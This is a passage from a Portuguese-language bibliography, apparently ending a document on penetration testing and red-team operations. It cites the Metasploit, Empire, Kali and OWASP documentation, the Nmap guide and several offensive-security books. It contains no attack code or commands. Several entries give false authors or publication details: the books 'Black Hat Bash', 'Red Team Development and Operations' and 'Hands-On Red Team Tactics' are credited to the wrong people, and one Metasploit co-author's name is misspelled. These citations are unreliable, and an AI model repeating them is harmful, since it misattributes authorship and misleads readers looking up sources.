Disponível em: <https://docs.rapid7.com/metasploit>.
Acesso em: 20 jun. 2026.

empire
BC-Security.
*Empire Documentation*.
Disponível em: <https://github.com/BC-SECURITY/Empire>.
Acesso em: 20 jun. 2026.

kali
Offensive Security.
*Kali Linux Documentation*.
Disponível em: <https://www.kali.org/docs>.
Acesso em: 20 jun. 2026.

nmap
LYON, Gordon.
*Nmap Network Scanning: The Official Nmap Project Guide to Network Discovery and Security Scanning*.
Sunnyvale: Insecure.Com LLC, 2009.

redteam
MCSHANE, Joe.
*Hands-On Red Team Tactics: A Practical Guide to Effective Cybersecurity Operations*.
Birmingham: Packt Publishing, 2023.

blackhatbash
HASSAN, Razi.
*Black Hat Bash: Creative Scripting for Hackers and Pentesters*.
San Francisco: No Starch Press, 2023.

pentest
WEIDMAN, Georgia.
*Penetration Testing: A Hands-On Introduction to Hacking*.
San Francisco: No Starch Press, 2014.

redteamfield
KENNEDY, David; O'GORMAN, Jim; KERNS, Devon; AHARONI, Mati.
*Metasploit: The Penetration Tester's Guide*.
San Francisco: No Starch Press, 2011.

adsecurity
SCHROEDER, Sean; WARNER, Matt.
*Red Team Development and Operations: A Practical Guide*.
Indianapolis: Wiley, 2022.

linux
SHOTTS, William.
*The Linux Command Line*.
2.ed. San Francisco: No Starch Press, 2019.

owasp
OWASP Foundation.
*OWASP Testing Guide v4*.
Disponível em: <https://owasp.org/www-project-web-security-testing-guide>.
Acesso em: 20 jun. 2026.

thebibliography
